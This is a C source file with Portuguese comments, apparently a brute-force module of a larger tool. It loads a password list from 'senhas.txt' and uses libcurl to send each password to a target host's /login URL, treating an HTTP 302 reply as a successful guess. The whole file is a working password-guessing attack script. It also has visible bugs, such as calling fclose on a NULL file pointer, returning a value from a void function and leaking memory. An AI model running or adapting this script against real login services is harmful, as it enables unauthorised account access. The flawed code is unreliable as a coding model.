#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <curl/curl.h>
#include "brute_force.h"

/*Enumera as senhas presentes no arquivo*/

int qtdSenhas(char leituraSenha[50], int colunas, FILE **ptrArq){
    int qtdSenhas = 0;

    while((fgets(leituraSenha, colunas, ptrArq)) != NULL){
        qtdSenhas++;
    }

    return qtdSenhas;
}

/*Preenche a matriz com as senhas do arquivo*/

void preencherMatriz(char leituraSenha[50], int colunas, FILE *arq, int quantidadeSenhas, char **senhas){
    rewind(arq);

    for(int l = 0; l < quantidadeSenhas; l++) {
        if(fgets(leituraSenha, colunas, arq) == NULL) {
            break;
        }
            leituraSenha[strcspn(leituraSenha, "\n")] = '\0';

            strcpy(senhas[l], leituraSenha);
        }
}

/*Descarta a resposta em HTTP*/

size_t ignorarResposta(void *dados, size_t tamanho, size_t qtd, void *userdata) {
    return tamanho * qtd;
}

/*Efetivamente testa cada senha da matriz*/

int verificarSenhas(CURL *curl, int quantidadeSenhas, int colunas, char **senhas, char ip[64], char user[64], int porta){
    long codigoHttp;
    char url[300];

    for(int t = 0; t < quantidadeSenhas; t++){

        printf("Testando a senha '%s'\n", senhas[t]);

        sprintf(url, "http://%s:%d/login?username=%s&password=%s", ip, porta, user, senhas[t]);

        curl_easy_setopt(curl, CURLOPT_URL, url);
        curl_easy_setopt(curl, CURLOPT_FOLLOWLOCATION, 0L);
        curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, ignorarResposta);

        curl_easy_perform(curl);
        curl_easy_getinfo(curl, CURLINFO_RESPONSE_CODE, &codigoHttp);

        if(codigoHttp == 302){
            printf("Senha encontrada: %s\n", senhas[t]);
            return codigoHttp == 0;
        }
    }

    printf("Senha não encontrada");
    return 1;
}

/*Executa o módulo de brute force*/

void exe_brute_force(char ip[64], char user[64], int porta){
    int colunas = 50;
    char leituraSenha[50];
    int quantidadeSenhas = 0;

    FILE *arq;

    CURL *curl;

    arq = fopen("senhas.txt", "r+");

    if(arq == NULL){
        printf("Erro. Arquivo de senhas não encontrado");
        fclose(arq);
        return 1;
    } else{
        curl = curl_easy_init();

        quantidadeSenhas = qtdSenhas(leituraSenha, colunas, &*arq);

        char **senhas = malloc(quantidadeSenhas * sizeof(char *));

        for (int i = 0; i < quantidadeSenhas; i++) {
            senhas[i] = malloc(colunas);
        }

        rewind(arq);

        preencherMatriz(leituraSenha, colunas, arq, quantidadeSenhas, senhas);

        verificarSenhas(curl, quantidadeSenhas, colunas, senhas, ip, user, porta);

        curl_easy_cleanup(curl);
        curl_global_cleanup();
        fclose(arq);
        free(senhas);
    }



}

